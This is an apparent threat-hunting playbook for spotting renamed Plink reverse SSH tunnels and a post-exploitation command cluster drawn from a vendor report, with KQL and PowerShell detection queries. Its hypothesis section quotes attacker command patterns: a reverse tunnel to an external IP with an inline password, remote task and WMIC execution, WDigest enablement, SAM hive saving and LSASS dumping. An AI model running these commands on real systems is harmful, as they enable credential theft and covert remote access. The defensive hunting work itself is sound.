# PEAK hunt H2 - Renamed Plink reverse tunnels and the post-exploitation command cluster (schtasks "docker", WMIC, WDigest, SAM, ProcDump, RAR)

> Limits: derived from Kaspersky Securelist "From EAGERBEE to PhantomNet 2026" (2026-12-03). Kaspersky publishes the renamed Plink file names, the tunnel command format, two SSH server IPs and the operator commands, but not every password, user name or internal IP. Individual commands are common admin activity; the signal is the combination. Commands not run on real hosts.

## Prepare

**Hypothesis.** If operators are active on a host, it shows Plink renamed as `anythink.exe`, `mozproxy.exe`, `frontpage.exe`, `psagent.exe`, `chromeupdate.exe` or `pagent.exe` running `-C -N -R <port>:<local_ip>:<port> <user>@107.148.37.48 -P 58311 -pw <pw>` (ports mostly 3389, 8291, 443, 80), and within the same hours a cluster of: `net user / net group ... /do`, `ping -w 1 -n 1 <ip> | findstr "TTL="`, `netstat -ano >>...tmp.ini`, `psping.exe -accepteula`, `iplircmd.exe /I` (legitimate ViPNet tool), `schtasks /Create /S <ip> ... /TN docker /RU system`, `wmic /node:<ip> process call create`, `wmic RDTOGGLE ... SetAllowTSConnections 1`, WDigest `UseLogonCredential` set to 1, `reg save hklm\sam`, renamed ProcDump (`proc.exe -ma <pid> -accepteula c:\windows\tasks\1.dmp`) and `rar.exe a -r -inul -m5 -hp<pw>` over document types.

**ATT&CK.** T1572 (Protocol Tunneling), T1036.003 (Rename Legitimate Utilities), T1087.002, T1069.002, T1018, T1049, T1053.005, T1047, T1021.001, T1112, T1003.001, T1003.002, T1560.001.

**Data sources.** Defender XDR `DeviceProcessEvents`, `DeviceNetworkEvents`, `DeviceRegistryEvents` with `../kql/k2_post_exploitation_command_cluster.kql` and `../kql/k3_hash_network_file_indicator_sweep.kql`; Sysmon EID 1 / EID 3 with Sigma `../sigma/03_renamed_plink_reverse_tunnel.yml`; Suricata sid 902700006; firewall logs for outbound TCP 58311; Task Scheduler Operational log (EID 106, 141) and Security EID 4698 on target hosts.

**Scope window.** May 2026 onward for the observed session; extend back as far as retention allows.

## Execute

1. Run `kql/k2` with `MinBehaviours = 3`, then lower to 2 on hosts already flagged by H1 or H3.
2. Look for Plink by metadata, whatever the file name:

```kql
// Author: Jarmi
DeviceProcessEvents
| where Timestamp > ago(30d)
| where ProcessVersionInfoOriginalFileName =~ "Plink" or ProcessVersionInfoProductName has "PuTTY"
| where FileName !~ "plink.exe" or ProcessCommandLine has_any ("107.148.37.48","5.39.253.206")
| project Timestamp, DeviceName, FileName, FolderPath, ProcessCommandLine, InitiatingProcessFileName, SHA256
```

3. Outbound SSH to unusual ports: `DeviceNetworkEvents | where RemotePort == 58311 or RemoteIP in ("107.148.37.48","5.39.253.206")`.
4. On targets of lateral movement, list scheduled tasks named `docker` and recent `TempExec_*` tasks:

```powershell
# Author: Jarmi
Get-ScheduledTask | Where-Object { $_.TaskName -eq 'docker' -or $_.TaskName -like 'TempExec_*' } | Format-List TaskName, TaskPath, Actions, Principal
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-TaskScheduler/Operational'; Id=106,141} -MaxEvents 1000 |
  Where-Object { $_.Message -match 'docker|TempExec_' } | Format-List TimeCreated, Id, Message
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' -Name UseLogonCredential -ErrorAction SilentlyContinue
Get-ChildItem C:\Windows\Tasks -Filter *.dmp -ErrorAction SilentlyContinue
```

5. Look for staging archives: `c:\users\*\tmp.dat` (RAR with header encryption), `sabg.log` (saved SAM hive), `%TEMP%\tmp.ini` (netstat output).

## Expected results

- Benign: Plink only under its own name, from known admin hosts, to known SSH servers; schtasks and WMIC usage from management tooling; WDigest `UseLogonCredential` absent or 0.
- Suspicious: any published renamed Plink name; `-R` forwards of 3389 or 8291 to an external host; a task named `docker` created remotely as SYSTEM; WDigest enabled; SAM saved to a `.log` file; LSASS dumped to `c:\windows\tasks\`.

## False positives

- Administrators using Plink tunnels for support (should not use renamed binaries or inline passwords to internet hosts).
- Legitimate container tooling creating a task named `docker` (check creator, target host and command).
- ViPNet administrators running `iplircmd.exe` (legitimate; only relevant inside the cluster).

## Action on match

- Block 107.148.37.48, 5.39.253.206 and 38.180.38.218 at the perimeter; kill the tunnel process after memory capture.
- Treat credentials on every host touched by WDigest enablement, SAM save or LSASS dump as compromised: reset accounts, rotate service and local admin passwords, set WDigest `UseLogonCredential` back to 0.
- Scope every IP passed to `schtasks /S`, `wmic /node:` and `net use \\<ip>` as a lateral-movement target and run H1 and H3 there.

## Knowledge

Renaming a tool changes the file name, not its PE version resources or its command-line grammar. Hunting on `OriginalFileName` and on flag combinations (`-N -R -pw`) survives the renaming that defeats name-based blocklists.
